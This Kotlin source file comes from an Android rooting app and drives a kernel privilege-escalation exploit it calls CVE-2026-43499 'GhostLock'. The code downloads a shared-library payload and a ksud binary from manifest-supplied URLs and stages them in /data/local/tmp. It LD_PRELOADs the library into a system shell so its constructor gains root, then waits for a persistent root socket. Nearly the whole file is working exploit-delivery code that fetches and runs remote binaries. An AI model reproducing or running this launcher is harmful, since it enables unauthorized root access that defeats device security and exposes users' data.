package com.senseisu.ssu.ui.sensei

import android.content.Context
import com.topjohnwu.superuser.Shell
import java.io.File

/**
 * CVE-2026-43499（GhostLock）执行器。
 *
 * 这条链和 99491 / 98260 的形态不同：载荷不是可执行文件，而是一个
 * **构造即执行**的共享库。上游的做法是把它 LD_PRELOAD 进一个 shell，
 * 构造函数在目标进程里完成 UAF 提权，然后在内核侧留一个常驻 socket：
 *
 *   /data/local/tmp/temp_su.sock
 *
 * 之后所有 root 操作都通过这个 socket 走，不再依赖进程树。
 *
 * 现状：注入与 socket 检测已实现；socket 的请求协议尚未逆向，
 * 所以这里只做到「提权 + 确认通道建立」，后续命令下发留待补。
 */
object GhostLock {

    private const val WORK = "/data/local/tmp/gl"
    private const val SOCK = "/data/local/tmp/temp_su.sock"
    private const val PRELOAD = "$WORK/preload.so"

    data class Result(
        val downloaded: Boolean,
        val injected: Boolean,
        val socketUp: Boolean,
        val detail: String,
    )

    /**
     * 准备并注入。
     *
     * @param payloadUrl 直链（来自 JailbreakFeed 的清单）
     * @param ksudUrl    配套 ksud，可为空
     */
    fun run(
        ctx: Context,
        payloadUrl: String,
        ksudUrl: String?,
        onLog: (String) -> Unit,
    ): Result {
        val ch = PrivilegeChannel.detect()
        if (ch.kind == PrivilegeChannel.Kind.NONE) {
            onLog("[fail] 没有可用通道（需要 root 或 Stellar）")
            return Result(false, false, false, "no-channel")
        }

        // 1) 下载载荷
        onLog("下载载荷…")
        val local = File(ctx.filesDir, "gl/preload.so")
        val got = JailbreakFeed.download(payloadUrl, local) { done, total ->
            if (total > 0) onLog("  ${done * 100 / total}%  ($done/$total)")
        }
        if (got == null) {
            onLog("[fail] 载荷下载失败，检查网络")
            return Result(false, false, false, "download-failed")
        }
        onLog("载荷就绪：${got.length()} 字节")

        var ksudLocal: File? = null
        if (!ksudUrl.isNullOrBlank()) {
            onLog("下载配套 ksud…")
            val k = File(ctx.filesDir, "gl/ksud")
            ksudUrl.let { u ->
                JailbreakFeed.download(u, k)?.let {
                    ksudLocal = it
                    onLog("ksud 就绪：${it.length()} 字节")
                }
            }
        }

        // 2) 推到 /data/local/tmp 并注入
        //    LD_PRELOAD 要求目标文件对被执行进程可读，且路径不能太长
        val script = buildString {
            append("mkdir -p '$WORK' || exit 1")
            append("; cp '${got.absolutePath}' '$PRELOAD' 2>/dev/null || exit 1")
            append(" && chmod 644 '$PRELOAD'")
            ksudLocal?.let {
                append(" && cp '${it.absolutePath}' '$WORK/ksud' && chmod 755 '$WORK/ksud'")
            }
            // 先把旧 socket 清掉，避免读到上一次的残留
            append(" ; rm -f '$SOCK' 2>/dev/null")
            append(" ; echo '[inject] 开始注入'")
            // 构造即执行：sh 起来的一瞬间构造函数就跑完了
            append(" ; LD_PRELOAD='$PRELOAD' /system/bin/sh -c 'echo injected' 2>&1")
            append(" ; rc=\$?; echo \"[inject] sh rc=\$rc\"")
            // 给内核侧一点时间把 socket 建起来
            append(" ; n=0; while [ \$n -lt 20 ]; do [ -S '$SOCK' ] && break; sleep 0.5; n=\\$((n+1)); done")
            append(" ; if [ -S '$SOCK' ]; then echo '[done] socket up'; else echo '[warn] socket absent'; fi")
            append(" ; id -u 2>/dev/null")
            append(" ; exit 0")
        }

        onLog("注入中…")
        val lines = mutableListOf<String>()
        val code = PrivilegeChannel.execShell(script) { lines += it; onLog(it) }

        val socketUp = lines.any { it.contains("socket up") }
        val injected = lines.any { it.contains("injected") }
        onLog(
            when {
                socketUp -> "提权通道已建立（$SOCK）"
                injected -> "注入完成，但 socket 未出现——可能内核侧被拦或载荷不匹配"
                else -> "注入未生效（rc=$code）"
            }
        )
        return Result(true, injected, socketUp, "rc=$code")
    }

    /** 探测 socket 是否存在（页面刷新时用） */
    fun socketPresent(): Boolean = runCatching {
        Shell.cmd("test -S '$SOCK' && echo y").exec().out.any { it.trim() == "y" }
    }.getOrDefault(false)
}
